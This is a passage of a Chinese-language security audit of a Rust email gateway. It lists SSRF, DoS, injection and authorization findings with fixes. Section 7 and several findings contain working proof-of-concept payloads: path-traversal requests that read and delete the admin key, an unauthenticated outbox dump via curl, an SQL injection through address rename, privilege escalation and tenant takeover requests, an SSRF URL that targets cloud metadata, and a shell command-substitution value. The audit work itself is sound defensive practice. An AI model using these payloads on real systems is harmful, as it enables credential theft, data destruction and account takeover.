**影响**：未认证删除已投递出站记录（审计/完整性问题）；系统身份伪造邮件（可做 prompt injection/钓鱼）；bounce 通知可能含攻击者控制的自由文本。

**修复**：未认证 DSN 不得触发破坏性清理（至少不要 delete）；bounce 必须通过 DKIM/DMARC/ARC 或可信来源认证，并与原信封收件人匹配；通知内容对 DSN 字段做结构化/转义；限速、去重、审计。

---

### H-07 入站 SMTP 无 SPF/DKIM/DMARC/PTR 与 TLS/AUTH（README 已承认的已知风险）

**位置**：[README.md:21](/Users/metercai/Desktop/chains/aimail-gateway/README.md#L21)、[README.md:89](/Users/metercai/Desktop/chains/aimail-gateway/README.md#L89)、[receiver.rs:303-307](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/receiver.rs#L303-L307)、[receiver.rs:1329-1331](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/receiver.rs#L1329-L1331)

**事实**：全仓库没有 SPF/DKIM/DMARC 实现，也没有 PTR/FCrDNS 校验；`SessionBuilder::new` 未启用 STARTTLS/AUTH，EHLO 只宣告 8BITMIME。SMTP 明文监听 `0.0.0.0:25`。[README.md:89](/Users/metercai/Desktop/chains/aimail-gateway/README.md#L89) 说明该版本不验证真实发件人、生产需自行补齐。

**影响**：所有以地址字符串为基础的安全判断（白名单、board 成员、陌生人命令、manager 身份）都可被伪造 `MAIL FROM` 绕过；入站正文/附件/激活码可被旁路窃听或中间人篡改；无来源信誉/速率控制。

**修复**：接入 SPF/DKIM/DMARC/ARC 与 PTR 校验，仅在通过后将认证结果供白名单与身份逻辑使用；提供严格的“未认证来源拒绝”开关；为入站 SMTP 配置 STARTTLS 与证书，明确要求可信 MTA 转发；在文档中明确本版本仅适合受信网络/实验环境。

---

### H-08 MIME 嵌套无深度/part 数限制，深层 multipart 可栈溢出使进程 abort

**位置**：[receiver.rs:193](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/receiver.rs#L193)、[receiver.rs:668](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/receiver.rs#L668)、[factory.rs:531-591](/Users/metercai/Desktop/chains/aimail-gateway/src/core/email/factory.rs#L531-L591)

**根因**：`mailparse::parse_mail` 对 multipart 递归解析且无深度限制（依赖源码已确认）；本项目自身 `walk_mime_parts`/`find_mime_part`/`body_signed_part` 也递归。一个 10 MB 的邮件可嵌套数千/数万层 multipart，递归栈溢出在 Rust 是 abort，整个进程终止。

**触发**：空发件人被 bounce 分支放行后可触发 `parse_bounce_dsn`；普通分支可用 `[WHOAMI]` 等陌生人命令通过白名单前检查后触发 MIME 解析。无需白名单即可触发。

**影响**：未认证远程稳定进程崩溃（HTTP+SMTP 全部中断）。

**修复**：在进入 mailparse 前做轻量结构扫描/限制嵌套深度（如 32）和总 part 数（如 1000）；把递归遍历改为迭代；超过上限直接 5xx 拒绝。考虑把解析放到有独立内存/栈限制的子进程。

---

### H-09 SMTP 单行无长度上限，且会话/连接限制不足

**位置**：[receiver.rs:1356-1392](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/receiver.rs#L1356-L1392)、[server.rs:91-96](/Users/metercai/Desktop/chains/aimail-gateway/src/core/server.rs#L91-L96)、[server.rs:22-59](/Users/metercai/Desktop/chains/aimail-gateway/src/core/server.rs#L22-L59)

**根因**：自建 SMTP 会话循环使用 `BufRead::read_line` 将一整行读入 `String`，之后才检查 `max_message_size`。命令行阶段没有任何行长限制；DATA 阶段可在读到换行前无限增长内存。读超时是“每次读 120s”，持续滴流不触发；没有会话总时长、写超时、每 IP 限速，只有全局 `max_connections=100` 的信号量。

**利用**：单连接发送不带换行的超长行（命令或 DATA）→ 内存持续增长；或 100 条连接每 119 秒发一个字节占满全部连接配额；或保持慢速写入耗尽阻塞线程。

**影响**：未认证 OOM/连接耗尽；合法邮件延迟或拒收，引发上游重试风暴。

**修复**：使用有界读取（命令 4KB、正文行/总量按 `max_message_size` 维护），在网络读取层就拒绝超限；设置会话总时限、DATA 时限、写超时和每 IP 连接/速率限制；对空闲/异常连接主动 421 断开。

---

### H-10 Webhook SSRF 防护存在三种绕过：IPv4-mapped IPv6、反斜杠解析差异、自动重定向

**位置**：[webhook_target.rs:25-42](/Users/metercai/Desktop/chains/aimail-gateway/src/core/webhook_target.rs#L25-L42)、[webhook_target.rs:149-207](/Users/metercai/Desktop/chains/aimail-gateway/src/core/webhook_target.rs#L149-L207)、[entry.rs:33-42](/Users/metercai/Desktop/chains/aimail-gateway/src/core/scheduler/entry.rs#L33-L42)

**根因**：

1. `ip_is_blocked` 对 IPv6 仅检查 ULA/link-local；`::ffff:127.0.0.1`、`::ffff:169.254.169.254` 等 IPv4-mapped 地址会被放行，TCP 层映射为对应 IPv4。
2. `validate_webhook_target`/`pinned_client` 手工按 `/ ? #` 拆 authority，不把 `\` 当作分隔符；Rust `url` crate（reqwest 使用）在特殊 scheme 中把 `\` 当作 `/`。例如 `http://169.254.169.254\@attacker.example/...`：校验器看到 host=`attacker.example`（公网，允许），实际请求解析为 host=`169.254.169.254`，路径被归一化。`resolve()` 只 pin 了 attacker.example，对 IP literal 无作用。
3. `reqwest::Client` 默认跟随最多 10 次重定向；pinned client 也未设置重定向策略。初始公网 URL 返回 `307/302 Location: http://169.254.169.254/...` 后，后续 hop 不再经过校验。

**利用**：system 作用域 key 配置一个通过校验的 webhook URL，触发邮件投递；网关向云 metadata/内网服务发起 POST。`X-Webhook-Signature` 也会随请求发送。

**影响**：盲 SSRF，可读云元数据凭据、访问内网管理面或端口；绕过 `allow_private_targets=false`。

**修复**：使用 `url::Url` 解析并使用其 host（禁止反斜杠/控制字符）；对 IPv4-mapped IPv6 先 `to_ipv4_mapped()` 再分类；采用 global-unicast 白名单同时阻断 0.0.0.0/8、100.64/10、multicast、broadcast、文档/保留段；所有 webhook client 设置 `.redirect(Policy::none())`，或对每一跳重新验证/pin。

---

### H-11 出站内部/外部分类仅按裸域名，shared-domain 内部地址可能走 SMTP

**位置**：[sender.rs:369-412](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/sender.rs#L369-L412)、[send.rs:625-652](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/send.rs#L625-L652)

**根因**：`send_email` 用完整地址判断内部收件人：

```rust
Ok(Some(ref inner)) if inner.is_active
    && (inner.system_id == api_key.system_id || inner.system_id.starts_with("shared-")) => internal
```

而 `SmtpRelay::filter_external_recipients` 对每个 `to/cc` 地址取 @ 后的裸域名再去 `lookup_domain_addr`；shared-domain 系统的 `system_domains` 只登记完整地址/系统锚，裸域通常查不到，于是被判为 external，进入 SMTP/MX 投递。出站记录的 `to/cc` 又包含完整的 internal+external 列表，因此同一封邮件既有 webhook 内部投递，也可能把内部地址放进 SMTP 信封。

**影响**：本应内部传递的邮件正文/内部地址泄露到外部 MX；若该 shared 域 MX 指回本网关，会自环或重复投递；与 H-07 结合可形成循环/身份混淆。

**修复**：出站收件人分类必须复用 API 的完整地址 + domain + shared-system 判断逻辑；统一地址规范化（小写、去尾点、IDN）；若 `recipients.rcpt` 存在，应以其为权威投递集合并交叉校验；对 board/系统发件人 sink 做显式排除。

---

### H-12 HTTP 鉴权前缓冲大请求体，且无并发/超时/频率限制

**位置**：[auth.rs:250-312](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/auth.rs#L250-L312)、[http.rs:69-72](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/http.rs#L69-L72)、[server.rs:154-184](/Users/metercai/Desktop/chains/aimail-gateway/src/core/server.rs#L154-L184)

**根因**：认证中间件在验证签名前先把整个请求体读入内存并缓存（普通路由 1 MB、附件路由 `attachment_max_size+1MB` 默认约 21 MB）。只要提供语法合法的随机身份/时间戳/签名字段，无需有效凭据即可触发。HTTP server 没有连接上限、头部/正文总超时、并发限制或按 IP 限流（只有部分激活端点有）；上传路由在 axum 中实际还受默认 2MB body limit 约束，但不构成安全缓解。

**影响**：未认证远程内存耗尽/连接池占满/OOM；slowloris。

**修复**：在鉴权前增加按 IP 的全局限流与并发上限；为 HTTP server 配置连接数、slow body/header 超时、请求总超时；优先在读取 body 前验证必要 header 格式；流式处理上传并落盘，避免整包内存；启用 tower `Timeout`/`ConcurrencyLimit` 与合适的 `DefaultBodyLimit`。

---

### H-13 agent-setup bootstrap 将不可信 `gateway`/Host 拼入 shell/PowerShell 脚本

**位置**：[agent_setup.rs:243-278](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/agent_setup.rs#L243-L278)、[agent_setup.rs:330-373](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/agent_setup.rs#L330-L373)、[agent_setup.rs:551-560](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/agent_setup.rs#L551-L560)、[agent_setup.rs:831-849](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/agent_setup.rs#L831-L849)

**根因**：`gateway` 来自 `?gateway=` 或 `Host`/`X-Forwarded-Host`，未经 URL/字符校验，直接替换进模板：

```sh
GATEWAY="${AIMAIL_GATEWAY:-@@GATEWAY@@}"
```

攻击者构造 `?host=dsh&gateway=http://x$(id)` 返回的脚本在被 `curl | sh` 执行时触发命令替换。PowerShell 模板使用单引号字面量，单引号同样可打破字符串。`/install` 返回的 `bootstrap` 命令也嵌入了未转义的 gateway URL。

**影响**：诱导 Agent/运维执行恶意 URL 时，在宿主机上以当前用户（通常可与网关同机或为 CI runner）执行任意命令；Endpoint 公开、无需认证。

**修复**：不信任 query/Host；优先使用服务端配置的 `api_endpoint_url()`；如必须接受，用 `url::Url` 严格解析、校验 scheme/host，并在 shell 中用单引号逃逸（`'` → `'\''`），PowerShell 用正确转义。禁用缓存。

---

### H-14 管理 API 默认明文 HTTP + `0.0.0.0`，且重放保护默认关闭

**位置**：[config.rs:720-726](/Users/metercai/Desktop/chains/aimail-gateway/src/core/config.rs#L720-L726)、[config.rs:157-168](/Users/metercai/Desktop/chains/aimail-gateway/src/core/config.rs#L157-L168)、[server.rs:127-135](/Users/metercai/Desktop/chains/aimail-gateway/src/core/server.rs#L127-L135)、[server.rs:154-184](/Users/metercai/Desktop/chains/aimail-gateway/src/core/server.rs#L154-L184)、[auth.rs:363-382](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/auth.rs#L363-L382)

**根因**：默认监听 `0.0.0.0:8080`，没有内置 TLS（`spawn_http_single_port` 直接 `axum::serve`）；`api.replay_protection` 默认 `false`，只有 ±120s 时间窗。请求签名保护完整性但不保护机密性。

**影响**：同网段/代理/Wi-Fi 路径上的被动监听者读取全部 API 明文（邮件正文、管理元数据、密钥前缀、激活码等）；在窗口内原样重放合法请求会再次被接受，可能重复发信、重复管理操作。

**修复**：默认只绑定回环，要求经 TLS 反向代理并校验受信代理来源；提供进程内 TLS 选项；把 `replay_protection` 默认改为 `true`（同时修复 H/M 中缓存键问题）；文档与部署脚本强制 TLS。

---

## 5. Medium 发现

### M-01 激活码完整明文写入 `activation_codes.code_prefix`

- [activation.rs:162-189](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/activation.rs#L162-L189) 把完整 `code` 作为第二个参数传给 `insert_activation_code`，[storage.rs:3216-3243](/Users/metercai/Desktop/chains/aimail-gateway/src/core/storage.rs#L3216-L3243) 直接写入 `code_prefix`。列名虽为 prefix，实际是完整凭据；尽管另有 `code_hash`。DB 备份/只读导出可拿走尚未过期的地址激活码。修复：只存展示前缀或根本不存；hash 是唯一查找依据。

### M-02 Webhook HMAC 未覆盖时间戳，签名可重放

- [utils.rs:17-26](/Users/metercai/Desktop/chains/aimail-gateway/src/core/email/utils.rs#L17-L26) 的 `sign_payload(secret, payload)` 不包含 `X-AIMail-Timestamp`；时间戳单独生成，接收方若只校验“签名 + 时间戳新鲜”无法防止旧签名被换新时间戳重放。修复：MAC 覆盖 `timestamp\npayload`（及 delivery id），接收方缓存去重；保留版本协商窗口。

### M-03 Send API 可注入 `_did_auth_results` 伪造 DID 认证结果

- [send.rs:715-740](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/send.rs#L715-L740) 把请求自定义 `headers` 原样并入 `inbound_headers`，不剥离 `_did_auth_results`；[records.rs:101-109](/Users/metercai/Desktop/chains/aimail-gateway/src/core/email/records.rs#L101-L109) 会把该键当成网关计算结果，[webhook.rs:151-169](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/webhook.rs#L151-L169) 在它非空时跳过真实的 DID/完整性评估。任意 agent key 可让接收方看到伪造的 `did.results`。修复：入站记录构建时拒绝/剥离所有 `_` 前缀及保留的 `did`/`x-aimail-*` 内部键，仅允许明确列出的外发头。

### M-04 DID 认证不校验链上 EmailBinding 的撤销/过期；无管理员 DID 解除接口

- [auth.rs:439-490](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/auth.rs#L439-L490) 仅查本地 `did_bindings.active = 1`；[storage.rs:2200-2217](/Users/metercai/Desktop/chains/aimail-gateway/src/core/storage.rs#L2200-L2217) 不检查链上 anchor 的撤销/有效期。链上撤销不能及时终止本地认证。另 API key 删除不撤销 DID 绑定，也没有管理员级 DID 撤销接口。修复：认证时校验 anchor 状态/有效期并在本地缓存中失效；提供 owner/管理员撤销流程，删除/禁用 agent 时级联。

### M-05 Send API 可为任意 `attachment_id` 给内部收件人创建下载权限

- [send.rs:996-1009](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/send.rs#L996-L1009) 对请求中的每个 `att.attachment_id` 无条件调用 `create_permission`，不校验附件存在或归属；[files.rs:142-178](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/files.rs#L142-L178) 仅凭 permission 放行下载。知道 UUID 的攻击者可给自己授予他人附件下载权。修复：先按 `attachment_id` 查 metadata 并校验 `sender_email == 当前发件人`；拒绝未知/未授权 ID。

### M-06 Board 邮件命令多处绕过 `role_permissions`，状态机/确认门不完整

- 命令面：[commands.rs:180-222](/Users/metercai/Desktop/chains/aimail-gateway/src/board/commands.rs#L180-L222)（complete 只查 assignee）、[commands.rs:240-339](/Users/metercai/Desktop/chains/aimail-gateway/src/board/commands.rs#L240-L339)（review/approve/reject 角色检查不足）、[commands.rs:341-371](/Users/metercai/Desktop/chains/aimail-gateway/src/board/commands.rs#L341-L371)（block 可由 assignee 绕过角色）、[commands.rs:655-746](/Users/metercai/Desktop/chains/aimail-gateway/src/board/commands.rs#L655-L746)（读命令仅 require_member）、[commands.rs:1125-1132](/Users/metercai/Desktop/chains/aimail-gateway/src/board/commands.rs#L1125-L1132)；HTTP 对照 [handlers.rs:57-80](/Users/metercai/Desktop/chains/aimail-gateway/src/board/handlers.rs#L57-L80) 则使用角色权限表。状态机与 reviewer 授权：[commands.rs:180-399](/Users/metercai/Desktop/chains/aimail-gateway/src/board/commands.rs#L180-L399)、[interceptor.rs:742-821](/Users/metercai/Desktop/chains/aimail-gateway/src/board/interceptor.rs#L742-L821)。可导致权限收紧被旁路、终态被复活、非成员被设为 reviewer、archived/frozen 被 `[Confirm]` 修改。修复：dispatcher 统一做角色权限校验并叠加 assignee/reviewer；集中定义合法状态转移；`review` 校验 reviewer 是成员；`[Confirm]` 套用生命周期 gate。

### M-07 `sending` 无崩溃恢复、readying 清扫竞态、在途投递不参与优雅关闭

- [email/storage.rs:436-456](/Users/metercai/Desktop/chains/aimail-gateway/src/core/email/storage.rs#L436-L456) 的 `claim_ready` 将状态置为 `sending`，但 [batch.rs:158-233](/Users/metercai/Desktop/chains/aimail-gateway/src/core/scheduler/batch.rs#L158-L233) 只清扫 `readying`；进程在 `sending` 期间退出会永久卡死该邮件。[entry.rs:117-142](/Users/metercai/Desktop/chains/aimail-gateway/src/core/scheduler/entry.rs#L117-L142) 的 spawn 任务不被 join，关闭时可能中断在途投递。`readying` 清扫仅依据 `created_at` 判定“卡住”，[receiver.rs:1052-1134](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/receiver.rs#L1052-L1134) 的附件保存若超过 `readying_stuck_secs` 会被误删或提前投递。修复：为准备/投递增加 lease 与心跳、恢复 `sending`；跟踪并 drain spawned 任务；事务化或“准备完成”标志。

### M-08 附件 TTL/清理语义缺陷：权限阻止删除、清理非终态邮件、计数失败 fail-open

- [flows.rs:420-528](/Users/metercai/Desktop/chains/aimail-gateway/src/core/scheduler/flows.rs#L420-L528) 当 `perm_count > 0` 时过期附件只移除 mail_id，不删文件/metadata，权限无 TTL，附件可永久保留；同一段对 `touched_mail_ids` 清理时未检查邮件状态，可删除 `readying/ready/sending` 中的邮件。[deliver.rs:288-305](/Users/metercai/Desktop/chains/aimail-gateway/src/core/scheduler/deliver.rs#L288-L305) 的计数查询 `unwrap_or(0/1)` 在 DB 瞬时错误时误判无引用并删除共享附件。修复：明确权限/引用的生命周期语义，过期时撤销下载权限；仅对终态邮件做级联删除；计数失败视为“仍被引用”并跳过。 

### M-09 公开激活/邮箱验证接口限流不一致

- 只有 legacy `/activate-address` 调用 `check_activation_limit`（[activation.rs:422-439](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/activation.rs#L422-L439)）；SDK 面向的 `/activate-address-code`（[activation.rs:957](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/activation.rs#L957)）无 IP 限流；`/public/email-verify/send` 仅按 email 120 秒 cooldown，无 IP/每日上限；`/public/apply-address` 无限流。反向代理后 `ConnectInfo` 为代理 IP，限流还可能变成全局 10 次失败即锁 5 分钟。修复：共享服务层限流（真实客户端 IP + 全局配额）；对公开申请/验证增加每日上限与并发上限；正确解析可信代理 IP。

### M-10 SMTP 会话状态不重置、8BITMIME 按 UTF-8 读导致非 UTF-8 邮件丢弃

- [receiver.rs:594-607](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/receiver.rs#L594-L607) 处理结束后未清空 `system_id/domain/persona/sender_whitelisted`，同一连接后续事务会残留上一个收件人/系统（RSET 无回调），结合 C-08 扩大攻击面。[receiver.rs:1356-1363](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/receiver.rs#L1356-L1363) 用 `String`/`read_line` 读取 DATA；EHLO 宣告 8BITMIME（依赖 mailin 0.6.5 FSM），但非 UTF-8 字节会被 `read_line` 拒绝并直接断开而非返回 SMTP 错误，合法 GBK 邮件丢失。修复：每事务独立状态，RSET/DATA 后彻底重置；DATA 按原始字节读取后用 `encoding_rs` 解码；不支持 8BITMIME 就不要宣告。

### M-11 附件类型白名单只看声明 Content-Type，无嗅探/隔离

- [factory.rs:396-414](/Users/metercai/Desktop/chains/aimail-gateway/src/core/email/factory.rs#L396-L414)、[factory.rs:541-553](/Users/metercai/Desktop/chains/aimail-gateway/src/core/email/factory.rs#L541-L553) 的 `attachment_allowed_types` 只比较 MIME 头；默认空 = 允许全部；无内容嗅探、无扩展名策略、无杀毒/quarantine。可伪装恶意文件绕类型策略，供下游预览/自动打开组件利用。修复：魔数嗅探、声明/实际不一致拒绝或降级；扩展名策略；隔离/扫描；下载强制 `Content-Disposition: attachment`、`X-Content-Type-Options: nosniff`。

### M-12 To/Cc 不去重不限量，逐附件逐收件人写权限造成 DB 放大

- [receiver.rs:824-854](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/receiver.rs#L824-L854)、[receiver.rs:1081-1116](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/receiver.rs#L1081-L1116) 解析到大量重复 To/Cc 地址后不 dedup、不限制数量，每个附件为每个收件人调用一次 `create_permission`。可通过一封建康范围邮件制造数万次 DB 写/失败日志，拖长连接与放大 webhook payload。修复：解析后立即去重、限制收件人数上限、批量写权限并跳过已存在项。

### M-13 HTML 实体解码顺序与出站 Markdown 链接属性注入

- [bodyproc.rs:245-256](/Users/metercai/Desktop/chains/aimail-gateway/src/core/email/bodyproc.rs#L245-L256)：先以未解码文本判断是否 HTML，再 `decode_html_entities`，`&lt;script&gt;` 可能最后变成原始标签进入下游 Markdown/HTML。[utils.rs:176-228](/Users/metercai/Desktop/chains/aimail-gateway/src/core/email/utils.rs#L176-L228)：链接正则生成 `href="$2"` 前只转义 `& < >`，不转义双引号、不限制 `javascript:`/`data:` 协议。可将属性注入外发邮件 HTML（[sender.rs:113-118](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/sender.rs#L113-L118)）。修复：先规范化/解码再判断 HTML；使用安全的 Markdown 渲染器/HTML sanitizer；链接协议 allowlist；输出上下文转义。

### M-14 MX 直投不过滤私有/回环/链路本地 IP，且无 DNS pinning

- [mx.rs:67-97](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/mx.rs#L67-L97)、[mx.rs:103-117](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/mx.rs#L103-L117)、[mx_deliverer.rs:142-172](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/mx_deliverer.rs#L142-L172) 直接使用 MX 主机名让 lettre 重解析并连接；攻击者控制域名的 MX 可指向 127.0.0.1/内网主机/云 metadata，形成 SMTP 协议 SSRF/内网探测，且有 DNS rebinding 窗口。修复：解析 MX 后过滤私网/回环/link-local/ULA/多播/0.0.0.0；固定 IP 连接（SNI/Host 用主机名）；出口网络策略；`mx_dns_override` 仅运维可信配置。

### M-15 `probe-webhook` 可对内网/Metadata 做 TCP 探测

- [http.rs:4689-4740](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/http.rs#L4689-L4740) 只在 `addr.parse::<SocketAddr>()` 成功时拒绝 loopback；`localhost:6379` 解析失败后仍交给 `TcpStream::connect(addr)`；`169.254.169.254:80`、`10.x`、`[::ffff:127.0.0.1]` 均允许。system key 可据此做内网端口扫描。修复：解析所有结果并用统一的公网地址白名单过滤；只允许配置过的端点或限制为 platform/仅登记地址。

### M-16 部署与运行加固不足

- [deploy-bin.sh:185-204](/Users/metercai/Desktop/chains/aimail-gateway/deploy-bin.sh#L185-L204)：systemd `User=root`，无 `NoNewPrivileges/ProtectSystem/ProtectHome/PrivateTmp/CapabilityBoundingSet/SystemCallFilter` 等沙箱；[main.rs:81-93](/Users/metercai/Desktop/chains/aimail-gateway/src/main.rs#L81-L93)、[config.rs:296-311](/Users/metercai/Desktop/chains/aimail-gateway/src/core/config.rs#L296-L311) admin key 默认与数据库同目录，仅 warn；默认 `storage.encryption=false`；[server.rs:542-553](/Users/metercai/Desktop/chains/aimail-gateway/src/core/server.rs#L542-L553) 首次启动把 system key 明文打印到 stdout（进入 journald/docker logs）；PID 默认写 `/tmp`（root 进程，符号链接风险）；`/etc/aimail/config.toml` 未见 0600 安装步骤。修复：专用非 root 用户与 systemd 沙箱、`CAP_NET_BIND_SERVICE`；admin key 默认移出数据目录并强制 0600；默认启用 DB 加密；首次密钥仅写文件/TTY 一次性输出；PID 放 `/run` 且 `O_NOFOLLOW`。

### M-17 CI/发布供应链未固定引用，无签名与校验和

- [release.yml:31-44](/Users/metercai/Desktop/chains/aimail-gateway/.github/workflows/release.yml#L31-L44) 等使用 `actions/checkout@v5`、`dtolnay/rust-toolchain@master`、`actions/cache@v4`、`upload-artifact@v5`、`softprops/action-gh-release@v2` 等可变引用；release job 持有 `contents: write`。 [Cargo.toml:86-90](/Users/metercai/Desktop/chains/aimail-gateway/Cargo.toml#L86-L90) 的 `chain-sdk`/`centralized-chain-service` 用 `tag` 而非 commit rev。发布资产无 `SHA256SUMS`/签名/SBOM。修复：所有 Action 固定 commit SHA；git 依赖固定 40 位 rev；发布生成并签名校验和与 provenance；tag 发布前校验 Cargo version 与 tag 一致。

### M-18 开启重放保护时，重放缓存可用“替代 identity”绕过

- [auth.rs:190-208](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/auth.rs#L190-L208) 的 `X-Api-Identity` 不参与签名；[auth.rs:368](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/auth.rs#L368) 的重放键包含 identity；[storage.rs:3116-3126](/Users/metercai/Desktop/chains/aimail-gateway/src/core/storage.rs#L3116-L3126) 的候选 key 查询同时按 `domain_addr = ?` 与 `system_id = ?` 匹配。对同时可按“邮箱”和“system_id”定位的同一 key，捕获一个在 `replay_protection=true` 下已核验的请求后，把 `X-Api-Identity` 换成另一个仍能命中同一 key 的值即可绕过缓存继续重放（签名不覆盖 identity）。另外缓存键不含 body 哈希，不同请求同时间戳同路径会误报重复。修复：把 identity 纳入签名基串或至少以 key id + body hash 作为重放键。

---

## 6. Low 发现

| ID | 问题 | 位置 | 建议 |
| --- | --- | --- | --- |
| L-01 | `/health` 无认证泄露版本/commit、owner 邮箱、SMTP 端口、DID 策略 | [monitor.rs:14-32](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/monitor.rs#L14-L32)、[http.rs:57-59](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/http.rs#L57-L59) | 只返回 status/uptime，版本细节移到认证端点 |
| L-02 | 多处错误响应回显内部 DB/IO 错误详情 | [errors.rs:107-117](/Users/metercai/Desktop/chains/aimail-gateway/src/core/errors.rs#L107-L117) 及各 handler | 对外稳定错误码，详情写日志并关联 request id |
| L-03 | 不可信字符串固定字节切片可能 panic（如 `line[..6]`、反向 `rfind('<')/rfind('>')`） | [receiver.rs:1399](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/receiver.rs#L1399)、[receiver.rs:1406-1407](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/receiver.rs#L1406-L1407)、[receiver.rs:787-790](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/receiver.rs#L787-L790) | 用 `get()`/字节比较，先验证索引顺序 |
| L-04 | Board HTTP 列表无分页/上限；邮件命令无幂等去重 | [handlers.rs:98-136](/Users/metercai/Desktop/chains/aimail-gateway/src/board/handlers.rs#L98-L136)、[interceptor.rs:72-78](/Users/metercai/Desktop/chains/aimail-gateway/src/board/interceptor.rs#L72-L78) | 加 limit/cursor；为写命令加 message-id+verb 幂等键 |
| L-05 | `.dockerignore` 未排除 `config.toml`/`data/`/`*.system.key`；vendored mailin 无 checksum | [.dockerignore](/Users/metercai/Desktop/chains/aimail-gateway/.dockerignore)、[Dockerfile:25](/Users/metercai/Desktop/chains/aimail-gateway/Dockerfile#L25)、[Cargo.toml:68-69](/Users/metercai/Desktop/chains/aimail-gateway/Cargo.toml#L68-L69) | 扩展 ignore；改用 registry `mailin = "=0.6.5"` 或保留 tarball 校验和 |
| L-06 | 测试/CI 覆盖不足：`tests/` 被 .gitignore 忽略、sqlcipher 特性不测、无 audit/deny/secret scan；README “audit logging fully recorded” 与实现不符 | [.gitignore:7](/Users/metercai/Desktop/chains/aimail-gateway/.gitignore#L7)、[release.yml:76-79](/Users/metercai/Desktop/chains/aimail-gateway/.github/workflows/release.yml#L76-L79)、[README.md:56](/Users/metercai/Desktop/chains/aimail-gateway/README.md#L56) | 移除 tests 忽略；`cargo test --all-features`、`cargo audit/deny`、增加安全回归测试；修正文档表述或实现结构化审计表 |

---

## 7. 关键 PoC 摘要（无破坏性执行）

> 以下载荷均已通过代码路径核对；C-05 还在等 schema 的临时内存 SQLite 中实际执行验证。未对任何真实网关/租户数据发起利用。

### 7.1 读取 admin key（C-01）

```http
POST /api/v1/send
X-Api-Identity: <agent>
...
Content-Type: application/json

{"to":"attacker@example.net","markdown":"x",
 "attachments":[{"attachment_id":"/etc/aimail/admin","filename":"x.key",
                 "content_type":"application/octet-stream"}]}
```

需先为自身 `to` 白名单添加 `attacker@example.net`。

### 7.2 删除任意文件（C-02）

```json
{"to":"attacker@example.net","markdown":"x",
 "attachments":[{"attachment_id":"/etc/aimail/admin.key","filename":"a.bin",
                 "content_type":"application/octet-stream"}]}
```

邮件完成或 exhausted 后，MIME 清理路径 `join(attachment_id)` 命中绝对路径并被 `remove_file`。

### 7.3 未认证读取全部 outbox（C-03）

```bash
curl 'https://gateway.example/api/v1/public/outbox?email=%25@%25'
```

### 7.4 地址重命名 SQL 注入（C-05）

先以自己的 system key 注册：

```json
POST /api/v1/admin/systems/<own-sid>/addresses
{"email":"x'or'1'or'@<own-domain>","id":"tmp","manager_address":"m@example.net"}
```

再重命名：

```json
POST /api/v1/admin/systems/<own-sid>/addresses/rename
{"old_email":"x'or'1'or'@<own-domain>",
 "new_email":"x'||rowid||'@<own-domain>"}
```

`new` 必须是尚未注册的同域地址；`rowid` 拼接保证跨行更新不冲突，随后白名单/agent_state/board 数据被批量破坏。

### 7.5 系统作用域 → 平台作用域（C-06）

```json
POST /api/v1/admin/api-keys
{"system_id":"<own-system>","email_address":"evil.example",
 "category":"domain","scopes":["platform"]}
```

### 7.6 接管其他租户邮箱（C-07）

```json
POST /api/v1/admin/api-keys
{"system_id":"<own-system>","email_address":"victim@other-tenant.example",
 "category":"agent","scopes":["agent","agent_admin"]}
```

### 7.7 多 RCPT 白名单绕过（C-08）

```
MAIL FROM:<whitelisted-sender@example.net>
RCPT TO:<victim@gateway.example>     # 白名单 false，仍 250
RCPT TO:<anchor@gateway.example>     # 白名单 true，覆盖全局布尔值
DATA
To: victim@gateway.example, anchor@gateway.example
...
```

---

## 8. 已确认有效的安全控制

- **API 请求签名绑定**：`signature_base` 绑定 method、原始 path+query、timestamp、body SHA-256；HMAC 使用 `verify_slice` 常量时间比较；空 identity、过期/停用 key 均 fail-closed（[auth.rs:104-166](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/auth.rs#L104-L166)、[auth.rs:190-340](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/auth.rs#L190-L340)）。
- **DID 请求认证**：Ed25519 `did:key` 验签、`api-access` purpose 绑定、nonce 单次消费、±300s 时间窗；外部 `DID-Auth-Results` 头被剥离，不能仅靠伪造头获得可信结果（[did_request.rs](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/did_request.rs)、[records.rs:104-108](/Users/metercai/Desktop/chains/aimail-gateway/src/core/email/records.rs#L104-L108)）。
